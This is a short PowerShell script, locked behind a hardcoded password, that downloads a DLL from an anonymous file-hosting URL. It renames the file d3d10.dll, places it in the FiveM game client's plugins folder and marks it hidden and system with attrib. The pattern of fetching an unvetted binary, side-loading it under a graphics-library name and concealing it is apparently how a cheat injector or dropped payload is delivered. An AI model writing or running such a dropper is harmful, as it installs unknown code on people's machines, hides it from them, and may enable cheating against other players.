$pass = "powershellX"

$inputPass = Read-Host "Enter Password"

if ($inputPass -ne $pass) {
    Write-Host "Incorrect password!"
    pause
    exit
}

Clear-Host
Write-Host "Password correct!"
Start-Sleep 2

Write-Host "Downloading file..."

$dest = "$env:LOCALAPPDATA\FiveM\FiveM.app\plugins"

if (!(Test-Path $dest)) {
    New-Item -ItemType Directory -Path $dest | Out-Null
}

$url = "https://files.catbox.moe/3irvfq.dll"
$temp = "$env:TEMP\temp.dll"

Invoke-WebRequest $url -OutFile $temp

if (!(Test-Path $temp)) {
    Write-Host "Download failed!"
    pause
    exit
}

Rename-Item $temp "d3d10.dll"

Move-Item "$env:TEMP\d3d10.dll" "$dest\d3d10.dll" -Force

attrib +h +s "$dest\d3d10.dll"

Clear-Host
Write-Host "SUCCESS!"

pause